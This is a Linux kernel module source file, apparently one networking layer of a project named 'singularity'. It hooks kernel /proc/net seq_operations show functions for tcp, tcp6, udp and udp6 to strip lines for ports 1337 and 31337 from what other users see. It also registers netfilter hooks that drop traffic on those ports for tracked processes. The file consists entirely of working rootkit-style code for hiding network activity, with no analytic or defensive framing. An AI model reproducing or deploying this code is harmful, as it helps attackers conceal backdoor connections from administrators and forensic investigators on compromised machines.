// SPDX-License-Identifier: GPL-2.0
#include <linux/kernel.h>
#include <linux/sched.h>
#include <linux/skbuff.h>
#include <linux/tcp.h>
#include <linux/udp.h>
#include <linux/in.h>
#include <linux/ip.h>
#include <linux/if_ether.h>
#include <linux/proc_fs.h>
#include <linux/seq_file.h>
#include <linux/string.h>
#include "singularity_core.h"

#if IS_ENABLED(CONFIG_NETFILTER)
#include <linux/netfilter.h>
#include <linux/netfilter_ipv4.h>
#include <net/net_namespace.h>

static struct nf_hook_ops g_nf_ops_in;
static struct nf_hook_ops g_nf_ops_out;
static bool g_nf_in_registered;
static bool g_nf_out_registered;

/*
 * Read the transport ports without assuming the IP header is linear or even
 * fully present in skb->data.  Headers may sit in fragments on the receive
 * path; skb_header_pointer() copies them into the on-stack buffers when
 * needed.  Returns false for anything that is not a complete IPv4 TCP/UDP
 * header, in which case the caller must accept the packet untouched.
 */
static bool sg_net_ports(const struct sk_buff *skb, __be16 *sport,
			 __be16 *dport)
{
	unsigned int noff = skb_network_offset(skb);
	struct iphdr iph_buf;
	const struct iphdr *iph;
	unsigned int ihl;

	if (!skb || skb->protocol != htons(ETH_P_IP))
		return false;

	iph = skb_header_pointer(skb, noff, sizeof(iph_buf), &iph_buf);
	if (!iph || iph->version != 4)
		return false;

	ihl = (unsigned int)iph->ihl * 4;
	if (ihl < sizeof(iph_buf))
		return false;

	if (iph->protocol == IPPROTO_TCP) {
		struct tcphdr th_buf;
		const struct tcphdr *th;

		th = skb_header_pointer(skb, noff + ihl, sizeof(th_buf),
					&th_buf);
		if (!th)
			return false;
		*sport = th->source;
		*dport = th->dest;
		return true;
	}

	if (iph->protocol == IPPROTO_UDP) {
		struct udphdr uh_buf;
		const struct udphdr *uh;

		uh = skb_header_pointer(skb, noff + ihl, sizeof(uh_buf),
					&uh_buf);
		if (!uh)
			return false;
		*sport = uh->source;
		*dport = uh->dest;
		return true;
	}

	return false;
}

static bool is_hidden_port(__be16 port)
{
	return port == htons(1337) || port == htons(31337);
}

static unsigned int nf_hook_in(void *priv, struct sk_buff *skb,
			       const struct nf_hook_state *state)
{
	__be16 sport, dport;

	if (sg_is_layer_disabled(6))
		return NF_ACCEPT;
	if (!sg_untrusted_caller() || !sg_entry_find_pid_any(current->tgid))
		return NF_ACCEPT;
	if (sg_net_ports(skb, &sport, &dport) && is_hidden_port(dport))
		return NF_DROP;
	return NF_ACCEPT;
}

static unsigned int nf_hook_out(void *priv, struct sk_buff *skb,
				const struct nf_hook_state *state)
{
	__be16 sport, dport;

	if (sg_is_layer_disabled(6))
		return NF_ACCEPT;
	if (!sg_untrusted_caller() || !sg_entry_find_pid_any(current->tgid))
		return NF_ACCEPT;
	if (sg_net_ports(skb, &sport, &dport) && is_hidden_port(sport))
		return NF_DROP;
	return NF_ACCEPT;
}
#endif /* CONFIG_NETFILTER */

static int (*orig_tcp4_seq_show)(struct seq_file *m, void *v);
static int (*orig_tcp6_seq_show)(struct seq_file *m, void *v);
static int (*orig_udp4_seq_show)(struct seq_file *m, void *v);
static int (*orig_udp6_seq_show)(struct seq_file *m, void *v);

static bool filter_net_line(const char *line, size_t len)
{
	if (strnstr(line, ":0539", len) ||   /* 1337 */
	    strnstr(line, ":7A69", len)) {   /* 31337 */
		return true;
	}
	return false;
}

static int hooked_tcp4_show(struct seq_file *m, void *v)
{
	size_t before;
	int rc;

	if (!orig_tcp4_seq_show)
		return 0;
	if (sg_is_layer_disabled(6) || !sg_untrusted_caller())
		return orig_tcp4_seq_show(m, v);

	before = m->count;
	rc = orig_tcp4_seq_show(m, v);
	if (rc == 0 && m->count > before && m->buf &&
	    filter_net_line(m->buf + before, m->count - before)) {
		m->count = before;
		sg_forensic_log(current->pid, "proc_net_tcp", "hidden_port", 0);
	}
	return rc;
}

static int hooked_tcp6_show(struct seq_file *m, void *v)
{
	size_t before;
	int rc;

	if (!orig_tcp6_seq_show)
		return 0;
	if (sg_is_layer_disabled(6) || !sg_untrusted_caller())
		return orig_tcp6_seq_show(m, v);

	before = m->count;
	rc = orig_tcp6_seq_show(m, v);
	if (rc == 0 && m->count > before && m->buf &&
	    filter_net_line(m->buf + before, m->count - before)) {
		m->count = before;
		sg_forensic_log(current->pid, "proc_net_tcp6", "hidden_port", 0);
	}
	return rc;
}

static int hooked_udp4_show(struct seq_file *m, void *v)
{
	size_t before;
	int rc;

	if (!orig_udp4_seq_show)
		return 0;
	if (sg_is_layer_disabled(6) || !sg_untrusted_caller())
		return orig_udp4_seq_show(m, v);

	before = m->count;
	rc = orig_udp4_seq_show(m, v);
	if (rc == 0 && m->count > before && m->buf &&
	    filter_net_line(m->buf + before, m->count - before)) {
		m->count = before;
		sg_forensic_log(current->pid, "proc_net_udp", "hidden_port", 0);
	}
	return rc;
}

static int hooked_udp6_show(struct seq_file *m, void *v)
{
	size_t before;
	int rc;

	if (!orig_udp6_seq_show)
		return 0;
	if (sg_is_layer_disabled(6) || !sg_untrusted_caller())
		return orig_udp6_seq_show(m, v);

	before = m->count;
	rc = orig_udp6_seq_show(m, v);
	if (rc == 0 && m->count > before && m->buf &&
	    filter_net_line(m->buf + before, m->count - before)) {
		m->count = before;
		sg_forensic_log(current->pid, "proc_net_udp6", "hidden_port", 0);
	}
	return rc;
}

int l6_net_init(void)
{
#if IS_ENABLED(CONFIG_NETFILTER)
	g_nf_ops_in.hook = nf_hook_in;
	g_nf_ops_in.pf = NFPROTO_IPV4;
	g_nf_ops_in.hooknum = NF_INET_PRE_ROUTING;
	g_nf_ops_in.priority = NF_IP_PRI_FIRST;

	g_nf_ops_out.hook = nf_hook_out;
	g_nf_ops_out.pf = NFPROTO_IPV4;
	g_nf_ops_out.hooknum = NF_INET_POST_ROUTING;
	g_nf_ops_out.priority = NF_IP_PRI_LAST;

	if (!g_nf_in_registered &&
	    nf_register_net_hook(&init_net, &g_nf_ops_in) == 0)
		g_nf_in_registered = true;
	if (!g_nf_out_registered &&
	    nf_register_net_hook(&init_net, &g_nf_ops_out) == 0)
		g_nf_out_registered = true;
#endif

	/* Hook the real seq_operations slots; capture originals. */
	{
		struct seq_operations *tcp4 = g_syms.tcp4_seq_ops;
		struct seq_operations *udp4 = g_syms.udp_seq_ops;
		struct seq_operations *tcp6 = sg_ksym("tcp6_seq_ops");
		struct seq_operations *udp6 = sg_ksym("udp6_seq_ops");

		if (tcp4)
			sg_install_hook("l6_net_tcp4", SG_HOOK_FNPTR,
					&tcp4->show, hooked_tcp4_show,
					(void **)&orig_tcp4_seq_show);
		if (tcp6)
			sg_install_hook("l6_net_tcp6", SG_HOOK_FNPTR,
					&tcp6->show, hooked_tcp6_show,
					(void **)&orig_tcp6_seq_show);
		if (udp4)
			sg_install_hook("l6_net_udp4", SG_HOOK_FNPTR,
					&udp4->show, hooked_udp4_show,
					(void **)&orig_udp4_seq_show);
		if (udp6)
			sg_install_hook("l6_net_udp6", SG_HOOK_FNPTR,
					&udp6->show, hooked_udp6_show,
					(void **)&orig_udp6_seq_show);
	}

	return 0;
}

void l6_net_exit(void)
{
#if IS_ENABLED(CONFIG_NETFILTER)
	if (g_nf_in_registered) {
		nf_unregister_net_hook(&init_net, &g_nf_ops_in);
		g_nf_in_registered = false;
	}
	if (g_nf_out_registered) {
		nf_unregister_net_hook(&init_net, &g_nf_ops_out);
		g_nf_out_registered = false;
	}
#endif
	sg_uninstall_hook("l6_net_udp6");
	sg_uninstall_hook("l6_net_udp4");
	sg_uninstall_hook("l6_net_tcp6");
	sg_uninstall_hook("l6_net_tcp4");
}
